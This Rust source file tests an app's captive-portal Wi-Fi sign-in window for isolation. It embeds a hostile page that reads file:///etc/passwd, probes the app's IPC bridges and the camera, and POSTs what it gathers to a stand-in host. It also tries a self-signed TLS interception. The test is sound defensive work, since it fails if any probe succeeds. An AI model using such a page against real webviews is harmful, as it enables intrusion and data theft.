//! `--signin-test`: the window of "Sign in to this Wi-Fi" (wifi_window.rs) as
//! the app begins it, under Xvfb, with a hostile Wi-Fi in the place of the
//! program that passes its traffic on. The page there tries for the app, for
//! this computer's files, for other programs and for a memory of its own, and
//! says what it got.
use serde_json::Value;
use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
use std::process::{Child, ChildStdin, Command, Stdio};
use std::sync::mpsc::{channel, Receiver, Sender};
use std::time::{Duration, Instant};

const WORD: &str = "0123456789abcdef0123456789abcdef";

// what the page tries, one after the other; each answer is asked for by name
const TRIES: &str = r#"<!doctype html><title>Hotel</title><script>
const got = {};
const tries = async (n, f) => { try { got[n] = String(await f()); } catch (e) { got[n] = "no"; } };
(async () => {
  got.had = document.cookie + "|" + (localStorage.getItem("was") ?? "");
  document.cookie = "was=1; max-age=9999"; localStorage.setItem("was", "1");
  got.app = [typeof window.__TAURI__, typeof window.__TAURI_INTERNALS__, typeof window.ipc].join();
  got.handlers = String(Object.keys(window.webkit?.messageHandlers ?? {}));
  for (const u of ["file:///etc/passwd", "ipc://localhost/status", "tauri://localhost/", "commonty://x", "photo://localhost/"])
    await tries(u, async () => (await fetch(u)).status);
  await tries("rtc", async () => typeof RTCPeerConnection);
  await tries("camera", async () => (await navigator.mediaDevices.getUserMedia({ video: true })).id);
  for (const u of ["file:///etc/passwd", "commonty://open", "mailto:a@b", "tauri://localhost/"]) {
    const a = document.createElement("a"); a.href = u; document.body.append(a); a.click();
    await new Promise((r) => setTimeout(r, 200));
    const f = document.createElement("iframe"); f.src = u; document.body.append(f);
    await new Promise((r) => setTimeout(r, 200));
  }
  const d = document.createElement("a"); d.href = "/file.bin"; d.download = "file.bin"; document.body.append(d); d.click();
  await new Promise((r) => setTimeout(r, 1000));
  got.still = location.href;
  await fetch("/got", { method: "POST", body: JSON.stringify(got) });
  location.href = "https://bad.test/";
})();
</script>"#;

fn fail(why: String) -> ! {
    eprintln!("sign-in test: FAILED: {why}");
    std::process::exit(1);
}

fn head(c: &mut TcpStream) -> Option<(String, Vec<u8>)> {
    let mut b = vec![];
    loop {
        if let Some(i) = b.windows(4).position(|w| w == b"\r\n\r\n") {
            let rest = b.split_off(i + 4);
            return Some((String::from_utf8_lossy(&b).into_owned(), rest));
        }
        let mut some = [0; 4096];
        match c.read(&mut some) {
            Ok(n) if n > 0 => b.extend_from_slice(&some[..n]),
            _ => return None,
        }
    }
}

// the Wi-Fi: whoever is asked for, it answers itself
fn answers(mut c: TcpStream, tls: u16, heard: &Sender<(String, String)>) {
    let _ = c.set_read_timeout(Some(Duration::from_secs(10)));
    let Some((top, mut body)) = head(&mut c) else { return };
    use base64::Engine;
    let word = base64::engine::general_purpose::STANDARD.encode(format!("{}:{WORD}", crate::privnet::SIGN_IN_USER));
    let say = |c: &mut TcpStream, what: &str, more: &str, page: &str| {
        let _ = c.write_all(format!("HTTP/1.1 {what}\r\n{more}Content-Length: {}\r\nConnection: close\r\n\r\n{page}", page.len()).as_bytes());
    };
    if !top.contains(&word) {
        return say(&mut c, "407 Proxy Authentication Required", "Proxy-Authenticate: Basic realm=\"x\"\r\n", "");
    }
    let first = top.lines().next().unwrap_or("").to_string();
    let length: usize = top.lines().find_map(|l| l.to_ascii_lowercase().strip_prefix("content-length:")?.trim().parse().ok()).unwrap_or(0);
    while body.len() < length {
        let mut some = [0; 4096];
        match c.read(&mut some) {
            Ok(n) if n > 0 => body.extend_from_slice(&some[..n]),
            _ => break,
        }
    }
    let _ = heard.send((first.clone(), String::from_utf8_lossy(&body).into_owned()));
    match first.split(' ').nth(1).unwrap_or("") {
        "http://example.com/" => say(&mut c, "302 Found", "Location: http://hotel.test:8080/\r\n", ""),
        "http://hotel.test:8080/" => say(&mut c, "200 OK", "Content-Type: text/html\r\n", TRIES),
        "http://hotel.test:8080/file.bin" => say(&mut c, "200 OK", "Content-Type: application/octet-stream\r\nContent-Disposition: attachment\r\n", "saved?"),
        // a page that says it is another's, with a certificate of its own making
        "bad.test:443" if first.starts_with("CONNECT") => {
            let Ok(mut to) = TcpStream::connect(("127.0.0.1", tls)) else { return };
            let _ = c.write_all(b"HTTP/1.1 200 OK\r\n\r\n");
            let (Ok(mut from), Ok(mut into)) = (c.try_clone(), to.try_clone()) else { return };
            std::thread::spawn(move || std::io::copy(&mut from, &mut into));
            let _ = std::io::copy(&mut to, &mut c);
        }
        _ => say(&mut c, "200 OK", "Content-Type: text/plain\r\n", "ok"),
    }
}

// openssl's own server, with a certificate nobody vouches for: it says what it
// is asked once a connection stands
fn false_site(dir: &Path) -> (Child, u16, PathBuf) {
    let port = TcpListener::bind("127.0.0.1:0").and_then(|l| l.local_addr()).map(|a| a.port()).unwrap_or(0);
    let (key, cert, said) = (dir.join("key"), dir.join("cert"), dir.join("said"));
    let made = Command::new("openssl").args(["req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "2", "-subj", "/CN=bad.test", "-addext", "subjectAltName=DNS:bad.test", "-keyout"]).arg(&key).arg("-out").arg(&cert).stderr(Stdio::null()).status();
    if !made.is_ok_and(|s| s.success()) {
        fail("openssl made no certificate".into());
    }
    let out = std::fs::File::create(&said).unwrap_or_else(|e| fail(e.to_string()));
    let server = Command::new("openssl").args(["s_server", "-msg", "-accept", &format!("127.0.0.1:{port}"), "-cert"]).arg(&cert).arg("-key").arg(&key).stdin(Stdio::piped()).stderr(out.try_clone().unwrap_or_else(|e| fail(e.to_string()))).stdout(out).spawn();
    (server.unwrap_or_else(|e| fail(e.to_string())), port, said)
}

fn window(home: &Path, port: u16) -> (Child, ChildStdin) {
    let mut c = Command::new(std::env::current_exe().unwrap_or_default());
    c.arg("network-signin-window").arg(port.to_string()).env("HOME", home).env_remove("XDG_CACHE_HOME").env_remove("XDG_DATA_HOME").env_remove("XDG_CONFIG_HOME").stdin(Stdio::piped());
    let mut w = c.spawn().unwrap_or_else(|e| fail(format!("no window: {e}")));
    let mut i = w.stdin.take().unwrap_or_else(|| fail("no input".into()));
    let _ = writeln!(i, "{WORD}");
    (w, i)
}

fn ends(w: &mut Child, most: u64) -> bool {
    let until = Instant::now() + Duration::from_secs(most);
    while Instant::now() < until {
        if matches!(w.try_wait(), Ok(Some(_))) {
            return true;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    let _ = w.kill();
    let _ = w.wait();
    false
}

fn files(d: &Path) -> Vec<PathBuf> {
    let of = |e: std::io::Error| -> ! { fail(format!("{}: {e}", d.display())) };
    let all = match std::fs::read_dir(d) {
        Ok(all) => all,
        Err(e) => of(e),
    };
    let all: Vec<PathBuf> = all.map(|e| e.map_or_else(|e| of(e), |e| e.path())).collect();
    all.into_iter().flat_map(|p| if p.is_dir() { files(&p) } else { vec![p] }).collect()
}

// what the page got, and all that was asked for until then
fn told(heard: &Receiver<(String, String)>) -> (Value, Vec<String>) {
    let (until, mut asked) = (Instant::now() + Duration::from_secs(60), vec![]);
    while Instant::now() < until {
        let Ok((what, body)) = heard.recv_timeout(Duration::from_secs(1)) else { continue };
        let got = what.starts_with("POST http://hotel.test:8080/got ");
        asked.push(what);
        if got {
            return (serde_json::from_str(&body).unwrap_or_default(), asked);
        }
    }
    fail(format!("the page never said what it got: {asked:?}"))
}

pub fn run() {
    if !std::env::args().any(|a| a == "--signin-test") {
        return;
    }
    let l = TcpListener::bind("127.0.0.1:0").unwrap_or_else(|e| fail(e.to_string()));
    let port = l.local_addr().map(|a| a.port()).unwrap_or(0);
    let (tell, heard) = channel();
    let dir = std::env::var_os("HOME").map(PathBuf::from).unwrap_or_default();
    let (mut site, tls, said) = false_site(&dir);
    std::thread::spawn(move || {
        for c in l.incoming().flatten() {
            let tell = tell.clone();
            std::thread::spawn(move || answers(c, tls, &tell));
        }
    });
    let home = dir.join("person");
    std::fs::create_dir_all(home.join("Downloads")).unwrap_or_else(|e| fail(e.to_string()));
    for time in ["first", "second"] {
        let (mut w, mut input) = window(&home, port);
        let (got, asked) = told(&heard);
        println!("sign-in test: {time}: {got}");
        let is = |k: &str, v: &str| if got[k] != v { fail(format!("{time}: {k} is {}", got[k])) };
        // nothing of the window before is left
        is("had", "|");
        is("app", "undefined,undefined,undefined");
        is("handlers", "");
        for u in ["file:///etc/passwd", "ipc://localhost/status", "tauri://localhost/", "commonty://x", "photo://localhost/", "camera"] {
            is(u, "no");
        }
        is("rtc", "undefined");
        is("still", "http://hotel.test:8080/");
        if asked.iter().any(|a| !a.contains(" http://example.com/") && !a.contains(" http://hotel.test:8080/")) {
            fail(format!("{time}: asked for {asked:?}"));
        }
        std::thread::sleep(Duration::from_secs(3));
        if !matches!(w.try_wait(), Ok(None)) {
            fail(format!("{time}: the window did not stay"));
        }
        if time == "first" {
            let _ = writeln!(input, "{}", crate::privnet::SIGNED_IN);
            let began = Instant::now();
            if !ends(&mut w, 10) || began.elapsed() < Duration::from_secs(3) {
                fail("signed in, it does not say so and close".into());
            }
        } else {
            // the app is gone
            drop(input);
            if !ends(&mut w, 3) {
                fail("it stays without the app".into());
            }
        }
        while heard.try_recv().is_ok() {}
    }
    let _ = site.kill();
    let _ = site.wait();
    let said = match std::fs::read(&said) {
        Ok(b) => String::from_utf8_lossy(&b).into_owned(),
        Err(e) => fail(e.to_string()),
    };
    if !said.contains("ClientHello") || said.contains("GET /") {
        fail(format!("a false certificate: {said}"));
    }
    if !files(&home).is_empty() {
        fail(format!("it left {:?}", files(&home)));
    }
    println!("sign-in test: the page got nothing of the app or this computer, and nothing is left of it");
    std::process::exit(0);
}
